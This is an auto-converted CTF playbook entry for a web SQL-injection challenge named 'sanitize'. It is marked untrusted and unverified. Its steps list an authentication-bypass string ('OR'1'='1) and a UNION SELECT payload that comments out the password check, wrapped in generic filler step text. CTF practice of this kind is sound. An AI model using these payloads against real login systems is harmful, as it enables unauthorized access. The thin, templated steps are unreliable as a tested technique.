---
id: challenge-sanitize-852769
name: sanitize
description: Public ctf 11 write-up for sanitize.
category: web
triggers: [sanitize, sql_injection, ctf 11]
tools: [sqlmap]
artifacts: []
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: jesusgavancho-ctf11-a245df780e96
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# sanitize

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-ctf11-a245df780e96.json` (`TECH-C7E00C1F66D285C3`)
**Source validation:** `imported`

## When to use

- sanitize
- sql_injection
- CTF 11

## Steps

### 1. Documented command 1

Run the documented command 1 and inspect its output. Documented artifact: select * from users where username = '123' AND password = '123';

### 2. Documented command 2

Run the documented command 2 and inspect its output. Documented artifact: select * from users where username = '123' AND password = '123';

### 3. Documented command 3

Run the documented command 3 and inspect its output. Documented artifact: 'OR'1'='1

### 4. Documented command 4

Run the documented command 4 and inspect its output. Documented artifact: <REDACTED_FLAG>

### 5. Documented command 5

Run the documented command 5 and inspect its output. Documented artifact: username = 'UNION SELECT * FROM users --' password = 1 payload = select * from users where username = ''UNION SELECT * FROM users --''AND password ='1'; --> payload = select * from users where username = '' UNION SELECT * FROM users

_No executable command or code block was present in the source._

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
